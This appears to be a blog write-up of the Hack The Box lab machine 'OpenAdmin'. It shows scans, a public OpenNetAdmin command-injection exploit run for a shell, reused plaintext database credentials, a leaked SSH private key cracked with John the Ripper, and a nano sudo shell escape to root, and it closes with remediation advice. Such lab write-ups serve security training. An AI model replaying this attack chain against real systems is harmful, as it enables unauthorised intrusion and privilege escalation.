---
layout: post
title: "Hack The Box: OpenAdmin"
box: "OpenAdmin"
box_ip: "10.129.1.143"
box_os: "Linux"
box_difficulty: "Easy"
box_image: /assets/images/machines/openadmin.png
categories: [hackthebox]
tags: [hackthebox, Web Application, Vulnerability Assessment, Injections, Software & OS exploitation, Cryptography, Authentication, Local File Inclusion, Weak Credentials, OS Command Injection, Directory Traversal, Hard-coded Credentials, SSH, OpenAdmin, SUDO Exploitation]
---

OpenAdmin is an easy difficulty Linux machine that features an outdated OpenNetAdmin CMS instance. The CMS is exploited to gain a foothold, and subsequent enumeration reveals database credentials. These credentials are reused to move laterally to a low privileged user. This user is found to have access to a restricted internal application. Examination of this application reveals credentials that are used to move laterally to a second user. A sudo misconfiguration is then exploited to gain a root shell.

### Initial Enumeration

At first I did nmap port scanning
```terminal
┌─[eu-dedivip-2]─[10.10.14.172]─[anogota9@htb-hyyea5b3hf]─[~]
└──╼ [★]$ sudo nmap -sS -sV -sC -T4 -O 10.129.1.143
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-14 09:49 EST
Nmap scan report for 10.129.1.143
Host is up (0.0080s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 4b:98:df:85:d1:7e:f0:3d:da:48:cd:bc:92:00:b7:54 (RSA)
|   256 dc:eb:3d:c9:44:d1:18:b1:22:b4:cf:de:bd:6c:7a:54 (ECDSA)
|_  256 dc:ad:ca:3c:11:31:5b:6f:e6:a4:89:34:7c:9b:e5:50 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=12/14%OT=22%CT=1%CU=34214%PV=Y%DS=2%DC=I%G=Y%TM=6B2001
OS:FB%P=x86_64-pc-linux-gnu)SEQ(SP=100%GCD=1%ISR=10B%TI=Z%CI=Z%II=I%TS=A)SE
OS:Q(SP=102%GCD=1%ISR=10E%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=105%GCD=1%ISR=10D%TI=Z
OS:%CI=Z%II=I%TS=A)SEQ(SP=106%GCD=1%ISR=105%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=FE%G
OS:CD=2%ISR=106%TI=Z%CI=Z%II=I%TS=A)OPS(O1=M552ST11NW7%O2=M552ST11NW7%O3=M5
OS:52NNT11NW7%O4=M552ST11NW7%O5=M552ST11NW7%O6=M552ST11)WIN(W1=7120%W2=7120
OS:%W3=7120%W4=7120%W5=7120%W6=7120)ECN(R=Y%DF=Y%T=40%W=7210%O=M552NNSNW7%C
OS:C=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%
OS:T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD
OS:=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=N)U1(R=Y%DF=N%T=4
OS:0%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 2 hops
```
Found two open ports, then move into Content Discovery.
There was only 3 directorys, all of them look kinda similar.
```terminal
┌─[eu-dedivip-2]─[10.10.14.172]─[anogota9@htb-hyyea5b3hf]─[~]
└──╼ [★]$ ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -u http://10.129.1.143/FUZZ

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.1.143/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

# directory-list-2.3-small.txt [Status: 200, Size: 10918, Words: 3499, Lines: 376, Duration: 11ms]
music                   [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 7ms]
artwork                 [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 7ms]
sierra                  [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 8ms]
:: Progress: [87664/87664] :: Job [1/1] :: 5714 req/sec :: Duration: [0:00:20] :: Errors: 0 ::
```
/music

<img width="1912" height="685" alt="image" src="https://github.com/user-attachments/assets/e99e001a-ee9b-4f5b-b187-f49df507020e" />

/artwork

<img width="1916" height="684" alt="image" src="https://github.com/user-attachments/assets/51eb56b4-7145-457e-b9f7-2093f23d061a" />

/sierra

<img width="1906" height="683" alt="image" src="https://github.com/user-attachments/assets/35915716-381c-4202-91ca-25702fd0f34c" />

So I looked around and found something intresting in /music uder login.
It redirected me into:

<img width="1918" height="489" alt="image" src="https://github.com/user-attachments/assets/373f7b51-537a-4458-9afb-816f424e3238" />

At first, it doesn't look suspicious, but after clicking into Download, I am dealing with OpenNetAdmin with version 18.1.1. This stems from a previous screenshot.
After searching it, in searchsploit showed me that.
```bash
OpenNetAdmin 13.03.01 - Remote Code Execution                                                                                                               | php/webapps/26682.txt
OpenNetAdmin 18.1.1 - Command Injection Exploit (Metasploit)                                                                                                | php/webapps/47772.rb
OpenNetAdmin 18.1.1 - Remote Code Execution                                                                                                                 | php/webapps/47691.sh
```
That version are vulnerable to RCE.
Using command `searchsploit -m php/webapps/47691.sh` i got it in my directory.
Only what i have to do is, to give executable permision to that script and run it out.

### How it works
Unvalidated input: OpenNetAdmin AJAX interface (xajax) passes user-supplied data (such as IP/tootip parameters via xajaxargs[]) into a ping feature (ws_ping in tooltips.inc.php) without proper sanitization or input validation.

### Gaining Accesss
Now i was able to obtain a system as www-data
```terminal
┌─[eu-dedivip-2]─[10.10.14.172]─[anogota9@htb-hyyea5b3hf]─[~]
└──╼ [★]$ ./47691.sh http://10.129.1.143/ona/
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
After digging, found two users because they had a /home directory.
```terminal
$ ls /home
jimmy
joanna
```
Later on found credentials in `/opt/ona/www/local/config` there was database_settings.inc.php, that file store those credentials.
```terminal
<?php

$ona_contexts=array (
  'DEFAULT' => 
  array (
    'databases' => 
    array (
      0 => 
      array (
        'db_type' => 'mysqli',
        'db_host' => 'localhost',
        'db_login' => 'ona_sys',
        'db_passwd' => 'n1nj4W4rri0R!',
        'db_database' => 'ona_default',
        'db_debug' => false,
      ),
    ),
    'description' => 'Default data context',
    'context_color' => '#D3DBFF',
  ),
);
```
Given the nature of these boxes, there’s a common pattern where passwords are frequently reused by different users across various services so, I decided to test this password via SSH, using the usernames I had managed to identify a little while ago.
```terminal
┌─[root@htb-hyyea5b3hf]─[/home/anogota9]
└──╼ #ssh jimmy@10.129.1.143
jimmy@10.129.1.143's password: 
Welcome to Ubuntu 18.04.3 LTS (GNU/Linux 4.15.0-70-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Mon Dec 14 21:54:27 UTC 2026

  System load:  0.0               Processes:             189
  Usage of /:   31.8% of 7.81GB   Users logged in:       1
  Memory usage: 17%               IP address for ens160: 10.129.1.143
  Swap usage:   0%


 * Canonical Livepatch is available for installation.
   - Reduce system reboots and improve kernel security. Activate at:
     https://ubuntu.com/livepatch

39 packages can be updated.
11 updates are security updates.

Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings


Last login: Mon Dec 14 21:20:29 2026 from 10.10.14.172
jimmy@openadmin:~$ 
```
And it worked, but there wasn't still a user.txt flag, so I had to dig dipper.
I've upload linpeas via python http.server.
Linpeas found a local port that is not frequently used.
```terminal
══╣ Active Ports (netstat)
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:52846         0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp6       0      0 :::80                   :::*                    LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -      
```
Mean exactly: 52846
Also those files are looking kinda intresting.
```bash
drwxr-xr-x 2 root root 4096 Nov 22  2019 /etc/apache2/sites-enabled
lrwxrwxrwx 1 root root 32 Nov 22  2019 /etc/apache2/sites-enabled/internal.conf -> ../sites-available/internal.conf
lrwxrwxrwx 1 root root 33 Nov 22  2019 /etc/apache2/sites-enabled/openadmin.conf -> ../sites-available/openadmin.conf
```
In internal.conf
Found that
```terminal
jimmy@openadmin:/etc/apache2/sites-enabled$ cat internal.conf 
Listen 127.0.0.1:52846

<VirtualHost 127.0.0.1:52846>
    ServerName internal.openadmin.htb
    DocumentRoot /var/www/internal

<IfModule mpm_itk_module>
AssignUserID joanna joanna
</IfModule>

    ErrorLog ${APACHE_LOG_DIR}/error.log
    CustomLog ${APACHE_LOG_DIR}/access.log combined

</VirtualHost>
```
Now I know what's are hosting under port 52846, so I move into /var/www/interla
And in index.html found a hash for user jimmy.
```bash
if (isset($_POST['login']) && !empty($_POST['username']) && !empty($_POST['password'])) {
              if ($_POST['username'] == 'jimmy' && hash('sha512',$_POST['password']) == '00e302ccdcf1c60b8ad50ea50cf72b939705f49f40f0dc658801b4680b7d758eebdc2e9f9ba8ba3ef8a8bb9a796d34ba2e856838ee9bdde852b8ec3b3a0523b1') {
```
Usubg tool CrackStation, crack it.

<img width="1070" height="57" alt="image" src="https://github.com/user-attachments/assets/b432067d-4e5e-46cb-97ab-33cb829c8ffe" />

Also, I check other files, and what they contain.
And the main.php
```terminal
jimmy@openadmin:/var/www/internal$ cat main.php 
<?php session_start(); if (!isset ($_SESSION['username'])) { header("Location: /index.php"); }; 
# Open Admin Trusted
# OpenAdmin
$output = shell_exec('cat /home/joanna/.ssh/id_rsa');
echo "<pre>$output</pre>";
?>
<html>
<h3>Don't forget your "ninja" password</h3>
Click here to logout <a href="logout.php" tite = "Logout">Session
</html>
```
Showed me that I was able to get a Joanna ID RSA. I could tunnel that, but it wasn't necessary; using curl, I can obtain that key.
```terminal
jimmy@openadmin:/var/www/internal$ curl http://127.0.0.1:52846/main.php
<pre>-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,2AF25344B8391A25A9B318F3FD767D6D

kG0UYIcGyaxupjQqaS2e1HqbhwRLlNctW2HfJeaKUjWZH4usiD9AtTnIKVUOpZN8
ad/StMWJ+MkQ5MnAMJglQeUbRxcBP6++Hh251jMcg8ygYcx1UMD03ZjaRuwcf0YO
ShNbbx8Euvr2agjbF+ytimDyWhoJXU+UpTD58L+SIsZzal9U8f+Txhgq9K2KQHBE
6xaubNKhDJKs/6YJVEHtYyFbYSbtYt4lsoAyM8w+pTPVa3LRWnGykVR5g79b7lsJ
ZnEPK07fJk8JCdb0wPnLNy9LsyNxXRfV3tX4MRcjOXYZnG2Gv8KEIeIXzNiD5/Du
y8byJ/3I3/EsqHphIHgD3UfvHy9naXc/nLUup7s0+WAZ4AUx/MJnJV2nN8o69JyI
9z7V9E4q/aKCh/xpJmYLj7AmdVd4DlO0ByVdy0SJkRXFaAiSVNQJY8hRHzSS7+k4
piC96HnJU+Z8+1XbvzR93Wd3klRMO7EesIQ5KKNNU8PpT+0lv/dEVEppvIDE/8h/
/U1cPvX9Aci0EUys3naB6pVW8i/IY9B6Dx6W4JnnSUFsyhR63WNusk9QgvkiTikH
40ZNca5xHPij8hvUR2v5jGM/8bvr/7QtJFRCmMkYp7FMUB0sQ1NLhCjTTVAFN/AZ
fnWkJ5u+To0qzuPBWGpZsoZx5AbA4Xi00pqqekeLAli95mKKPecjUgpm+wsx8epb
9FtpP4aNR8LYlpKSDiiYzNiXEMQiJ9MSk9na10B5FFPsjr+yYEfMylPgogDpES80
X1VZ+N7S8ZP+7djB22vQ+/pUQap3PdXEpg3v6S4bfXkYKvFkcocqs8IivdK1+UFg
S33lgrCM4/ZjXYP2bpuE5v6dPq+hZvnmKkzcmT1C7YwK1XEyBan8flvIey/ur/4F
FnonsEl16TZvolSt9RH/19B7wfUHXXCyp9sG8iJGklZvteiJDG45A4eHhz8hxSzh
Th5w5guPynFv610HJ6wcNVz2MyJsmTyi8WuVxZs8wxrH9kEzXYD/GtPmcviGCexa
RTKYbgVn4WkJQYncyC0R1Gv3O8bEigX4SYKqIitMDnixjM6xU0URbnT1+8VdQH7Z
uhJVn1fzdRKZhWWlT+d+oqIiSrvd6nWhttoJrjrAQ7YWGAm2MBdGA/MxlYJ9FNDr
1kxuSODQNGtGnWZPieLvDkwotqZKzdOg7fimGRWiRv6yXo5ps3EJFuSU1fSCv2q2
XGdfc8ObLC7s3KZwkYjG82tjMZU+P5PifJh6N0PqpxUCxDqAfY+RzcTcM/SLhS79
yPzCZH8uWIrjaNaZmDSPC/z+bWWJKuu4Y1GCXCqkWvwuaGmYeEnXDOxGupUchkrM
+4R21WQ+eSaULd2PDzLClmYrplnpmbD7C7/ee6KDTl7JMdV25DM9a16JYOneRtMt
qlNgzj0Na4ZNMyRAHEl1SF8a72umGO2xLWebDoYf5VSSSZYtCNJdwt3lF7I8+adt
z0glMMmjR2L5c2HdlTUt5MgiY8+qkHlsL6M91c4diJoEXVh+8YpblAoogOHHBlQe
K1I1cqiDbVE/bmiERK+G4rqa0t7VQN6t2VWetWrGb+Ahw/iMKhpITWLWApA3k9EN
-----END RSA PRIVATE KEY-----
</pre><html>
<h3>Don't forget your "ninja" password</h3>
Click here to logout <a href="logout.php" tite = "Logout">Session
</html>
```
And here it is got a ssh key.
Later on I had to use ssh2john. But before that I need to insert that RSA PRIVE KEY into file.

<img width="861" height="707" alt="image" src="https://github.com/user-attachments/assets/e6bf9c0f-0ec3-4dcf-9385-dab0f1fc74f9" />

Then `ssh2john ssh_key > ssh_key1`
Here is the output.
```bash
┌─[eu-dedivip-2]─[10.10.14.172]─[anogota9@htb-hyyea5b3hf]─[~]
└──╼ [★]$ cat ssh_key1
ssh_key:$sshng$1$16$2AF25344B8391A25A9B318F3FD767D6D$1200$906d14608706c9ac6ea6342a692d9ed47a9b87044b94d72d5b61df25e68a5235991f8bac883f40b539c829550ea5937c69dfd2b4c589f8c910e4c9c030982541e51b4717013fafbe1e1db9d6331c83cca061cc7550c0f4dd98da46ec1c7f460e4a135b6f1f04bafaf66a08db17ecad8a60f25a1a095d4f94a530f9f0bf9222c6736a5f54f1ff93c6182af4ad8a407044eb16ae6cd2a10c92acffa6095441ed63215b6126ed62de25b2803233cc3ea533d56b72d15a71b291547983bf5bee5b0966710f2b4edf264f0909d6f4c0f9cb372f4bb323715d17d5ded5f83117233976199c6d86bfc28421e217ccd883e7f0eecbc6f227fdc8dff12ca87a61207803dd47ef1f2f6769773f9cb52ea7bb34f96019e00531fcc267255da737ca3af49c88f73ed5f44e2afda28287fc6926660b8fb0267557780e53b407255dcb44899115c568089254d40963c8511f3492efe938a620bde879c953e67cfb55dbbf347ddd677792544c3bb11eb0843928a34d53c3e94fed25bff744544a69bc80c4ffc87ffd4d5c3ef5fd01c8b4114cacde7681ea9556f22fc863d07a0f1e96e099e749416cca147add636eb24f5082f9224e2907e3464d71ae711cf8a3f21bd4476bf98c633ff1bbebffb42d24544298c918a7b14c501d2c43534b8428d34d500537f0197e75a4279bbe4e8d2acee3c1586a59b28671e406c0e178b4d29aaa7a478b0258bde6628a3de723520a66fb0b31f1ea5bf45b693f868d47c2d89692920e2898ccd89710c42227d31293d9dad740791453ec8ebfb26047ccca53e0a200e9112f345f5559f8ded2f193feedd8c1db6bd0fbfa5441aa773dd5c4a60defe92e1b7d79182af16472872ab3c222bdd2b5f941604b7de582b08ce3f6635d83f66e9b84e6fe9d3eafa166f9e62a4cdc993d42ed8c0ad5713205a9fc7e5bc87b2feeaffe05167a27b04975e9366fa254adf511ffd7d07bc1f5075d70b2a7db06f2224692566fb5e8890c6e39038787873f21c52ce14e1e70e60b8fca716feb5d0727ac1c355cf633226c993ca2f16b95c59b3cc31ac7f641335d80ff1ad3e672f88609ec5a4532986e0567e169094189dcc82d11d46bf73bc6c48a05f84982aa222b4c0e78b18cceb15345116e74f5fbc55d407ed9ba12559f57f37512998565a54fe77ea2a2224abbddea75a1b6da09ae3ac043b6161809b630174603f33195827d14d0ebd64c6e48e0d0346b469d664f89e2ef0e4c28b6a64acdd3a0edf8a61915a246feb25e8e69b3710916e494d5f482bf6ab65c675f73c39b2c2eecdca6709188c6f36b6331953e3f93e27c987a3743eaa71502c43a807d8f91cdc4dc33f48b852efdc8fcc2647f2e588ae368d69998348f0bfcfe6d65892aebb86351825c2aa45afc2e6869987849d70cec46ba951c864accfb8476d5643e7926942ddd8f0f32c296662ba659e999b0fb0bbfde7ba2834e5ec931d576e4333d6b5e8960e9de46d32daa5360ce3d0d6b864d3324401c4975485f1aef6ba618edb12d679b0e861fe5549249962d08d25dc2dde517b23cf9a76dcf482530c9a34762f97361dd95352de4c82263cfaa90796c2fa33dd5ce1d889a045d587ef18a5b940a2880e1c706541e2b523572a8836d513f6e688444af86e2ba9ad2ded540deadd9559eb56ac66fe021c3f88c2a1a484d62d602903793d10d
```
Then `john ssh_key1 --wordlist=/usr/share/wordlist/rockyou.txt`
```bash
bloodninjas      (joanna-enc)
```
Here a password for that key.
Before login as joanna, I had to give permission 600 `chmod 600 ssh_key`
That gives read and write permissions.
```terminal
┌─[eu-dedivip-2]─[10.10.14.172]─[anogota9@htb-8eh5o6rwxp]─[~]
└──╼ [★]$ ssh -i ssh_key joanna@10.129.1.143
The authenticity of host '10.129.1.143 (10.129.1.143)' can't be established.
ED25519 key fingerprint is SHA256:wrS/uECrHJqacx68XwnuvI9W+bbKl+rKdSh799gacqo.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.1.143' (ED25519) to the list of known hosts.
Enter passphrase for key 'ssh_key': 
Welcome to Ubuntu 18.04.3 LTS (GNU/Linux 4.15.0-70-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Mon Dec 14 22:31:13 UTC 2026

  System load:  0.0               Processes:             204
  Usage of /:   31.8% of 7.81GB   Users logged in:       2
  Memory usage: 17%               IP address for ens160: 10.129.1.143
  Swap usage:   0%


 * Canonical Livepatch is available for installation.
   - Reduce system reboots and improve kernel security. Activate at:
     https://ubuntu.com/livepatch

39 packages can be updated.
11 updates are security updates.

Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings


Last login: Mon Dec 14 21:26:09 2026 from 10.10.14.172
joanna@openadmin:~$ cat user.txt 
5ee3f131985223e0c0c40********
```
There you go.
### Privilege Escalation
```terminal
joanna@openadmin:~$ sudo -l
Matching Defaults entries for joanna on openadmin:
    env_keep+="LANG LANGUAGE LINGUAS LC_* _XKB_CHARSET", env_keep+="XAPPLRESDIR XFILESEARCHPATH XUSERFILESEARCHPATH",
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, mail_badpass

User joanna may run the following commands on openadmin:
    (ALL) NOPASSWD: /bin/nano /opt/priv
```
On gtfobins I can find how to escalte to root via nano.
```terminal
sudo /bin/nano /opt/priv
^R^X
reset; sh 1>&0 2>&0
# cat root.txt
26e0d2e92df14f8884c4cb*******
```

### Summary

Attack chain: content discovery revealed a hidden OpenNetAdmin 18.1.1 instance → exploited unauthenticated command injection in its AJAX ws_ping feature → www-data shell → found database credentials in a config file (n1nj4W4rri0R!) → reused the password over SSH as jimmy → LinPEAS revealed a locally-bound internal site on port 52846 hosted under a different user (joanna, via Apache MPM-ITK) → found a leaked encrypted private SSH key for joanna inside that internal app's source → cracked the key's passphrase with John the Ripper and rockyou.txt → SSH as joanna → a narrowly-scoped sudo rule allowing /bin/nano /opt/priv → abused nano's command-execution feature (GTFOBins) to spawn a root shell.

This box was a great demonstration of how internal-only services (bound to 127.0.0.1) aren't actually "hidden" once you have any shell on the box — curl from the inside reaches them just fine. It also reinforced two recurring lessons from previous boxes: credentials get reused far more than they should, and even a single allowed sudo command, if it's an editor or similar tool, can usually be escalated through GTFOBins.
Remediation: never store database or service credentials in plaintext config files reachable by the web server user, don't reuse passwords across different accounts and services, encrypt private keys with strong passphrases, and avoid granting sudo access to interactive programs like text editors — they almost always have a documented privilege-escalation path.

<script>
document.addEventListener("DOMContentLoaded", function() {
  const content = document.querySelector('.markdown-body');
  if (!content) return;

  // Automatyczne dane z Front Matter na górze strony
  const boxName = "{{ page.box }}";
  const boxIp = "{{ page.box_ip }}";
  const boxOs = "{{ page.box_os }}";
  const boxDiff = "{{ page.box_difficulty }}";

  if (!boxName) return;

  // 1. Tworzymy kontener dwukolumnowy (Sidebar + Tekst)
  const wrapper = document.createElement('div');
  wrapper.className = 'blog-layout-wrapper';

  // 2. Tworzymy boczny panel (Sidebar)
  const aside = document.createElement('aside');
  aside.className = 'dynamic-sidebar';
  aside.innerHTML = `<h3 class="sidebar-box-title">HTB: ${boxName}</h3>`;
  
  const ul = document.createElement('ul');
  ul.className = 'sidebar-menu';

  // AUTOMATYKA: Łapiemy wszystkie prawdziwe podrozdziały (h2) z Twojego tekstu
  const headings = content.querySelectorAll('h2');
  
  if (headings.length > 0) {
    headings.forEach((heading, index) => {
      // Generujemy bezpieczne ID dla linku, jeśli nagłówek go nie ma
      if (!heading.id) {
        heading.id = 'section-' + index;
      }
      
      const li = document.createElement('li');
      // Pierwszy element dostaje klasę 'active' na start
      li.className = 'sidebar-item' + (index === 0 ? ' active' : '');
      li.innerHTML = `<a href="#${heading.id}">${heading.innerText}</a>`;
      ul.appendChild(li);
    });
  } else {
    // Rezerwowy punkt, gdyby w poście nie było jeszcze żadnych nagłówków h2
    const li = document.createElement('li');
    li.className = 'sidebar-item active';
    li.innerHTML = `<a href="#">overview</a>`;
    ul.appendChild(li);
  }
  aside.appendChild(ul);

  // 3. Kontener na właściwy tekst artykułu
  const articleContainer = document.createElement('div');
  articleContainer.className = 'main-article-content';

  // Przebudowa struktury kodu na stronie
  content.parentNode.insertBefore(wrapper, content);
  wrapper.appendChild(aside);
  wrapper.appendChild(articleContainer);
  articleContainer.appendChild(content);

  // 4. Generowanie paska parametrów pod głównym tytułem (h1)
  const mainTitle = articleContainer.querySelector('h1');
  if (boxIp || boxOs || boxDiff) {
    const metaBar = document.createElement('div');
    metaBar.className = 'post-htb-metadata-bar';

    const osIcon = boxOs && boxOs.toLowerCase() === 'linux' ? '🐧' : '🪟';
    
    metaBar.innerHTML = `
      <div class="meta-bar-item">
        <span class="meta-bar-label">TARGET IP:</span>
        <span class="meta-bar-value target-ip">${boxIp ? boxIp : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">OS:</span>
        <span class="meta-bar-value">${osIcon} ${boxOs ? boxOs : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">DIFFICULTY:</span>
        <span class="meta-bar-value diff-text ${boxDiff ? boxDiff.toLowerCase() : ''}">${boxDiff ? boxDiff : 'N/A'}</span>
      </div>
    `;

    // Wstrzykujemy pasek idealnie pod główny nagłówek h1 (np. Anogota9)
    if (mainTitle) {
      mainTitle.parentNode.insertBefore(metaBar, mainTitle.nextSibling);
    } else {
      content.insertBefore(metaBar, content.firstChild);
    }
  }

  // Automatyczne przełączanie podświetlenia menu podczas przewijania strony (Scroll Spy)
  window.addEventListener('scroll', () => {
    let current = '';
    headings.forEach(heading => {
      const headingTop = heading.getBoundingClientRect().top;
      if (headingTop < 100) {
        current = heading.id;
      }
    });

    if (current) {
      document.querySelectorAll('.sidebar-item').forEach(li => {
        li.classList.remove('active');
        const a = li.querySelector('a');
        if (a && a.getAttribute('href') === `#${current}`) {
          li.classList.add('active');
        }
      });
    }
  });
});
</script>
